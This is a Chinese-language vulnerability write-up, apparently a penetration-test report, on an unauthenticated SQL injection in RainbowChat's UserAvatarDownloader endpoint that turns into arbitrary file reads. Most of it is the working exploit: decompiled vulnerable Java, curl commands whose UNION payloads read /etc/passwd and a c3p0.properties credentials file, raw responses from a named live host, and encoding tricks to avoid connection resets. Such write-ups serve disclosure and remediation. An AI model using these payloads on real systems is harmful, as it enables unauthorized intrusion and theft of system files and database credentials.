# RainbowChat UserAvatarDownloader 免认证 SQL 注入 → 任意文件读取

## 入口
GET https://<IM_HOST>/rainbowchat-pro/UserAvatarDownloader?action=ad&user_uid=<payload>
无 Cookie / Token / Authorization。nginx 反代到 Tomcat 8080。

## 源码（反编译 UserAvatarDownloader.class）
```java
String user_uid = request.getParameter("user_uid");
// 直接字符串拼接，无参数化、无鉴权
String sql = "Select user_avatar_file_name from missu_users where user_uid='" + user_uid + "'";
// ... 执行查询，取一行一列
String fileName = rs.getString(1);
String fileFullPath = BaseConf.getDIR_USER_AVATAR_UPLOAD() + fileName; // 上传根目录 + 返回值
if (FileHelper.isFileExist(fileFullPath)) {
    FileDownload.download(response, fileFullPath, fileName);
}
```
关键点：SQL 的返回值被直接当成「上传目录下的文件名」，所以 UNION 出来的字符串就是可控的读取路径。

## 基线与利用
```bash
# 0) 基线：免认证可取任一用户头像
curl -sk --noproxy '*' -D- -o /dev/null \
  'https://<IM_HOST>/rainbowchat-pro/UserAvatarDownloader?action=ad&user_uid=400215'

# 1) 注入定性：UNION 单行单列，读容器 hostname
curl -sk --noproxy '*' -D- \
  -G 'https://<IM_HOST>/rainbowchat-pro/UserAvatarDownloader' \
  --data-urlencode 'action=ad' \
  --data-urlencode "user_uid=1' union select '../../../../etc/hostname'-- -"

# 2) 读其他文件（上传目录实测 /data/chatx/avatar/，4 个 ../ 到根）
#    user_uid=1' union select '../../../../etc/passwd'-- -
#    user_uid=1' union select '../../../../opt/dxpay/app/WEB-INF/classes/c3p0.properties'-- -
```

## 实测回显（原始）
请求（无 Cookie）：
```
GET /rainbowchat-pro/UserAvatarDownloader?action=ad&user_uid=1%27%20union%20select%20%27..%2F..%2F..%2F..%2Fetc%2Fhostname%27--%20- HTTP/2
Host: chat.dxpayapp.com
```
响应：
```
HTTP/2 200
content-disposition: inline;filename="../../../../etc/hostname"
content-type: image/jpeg

b265b4ca37fe
```
（正文 13 字节 = 容器 hostname）

## 边界
- 原 SQL 只返回一行一列，UNION 必须严格一列，否则报错。
- 上传根目录因部署而异（本目标 /data/chatx/avatar/），层级不同要调整 ../ 数量。
- 该注入是「返回值 → 路径」型，读库数据需靠把子查询结果放进 select 项；是否有回显取决于错误处理，需现场确认。
- literal `../` 在该系列端点上可能被 TLS 层重置（curl 35），必须 URL 编码（%2e%2e%2f）。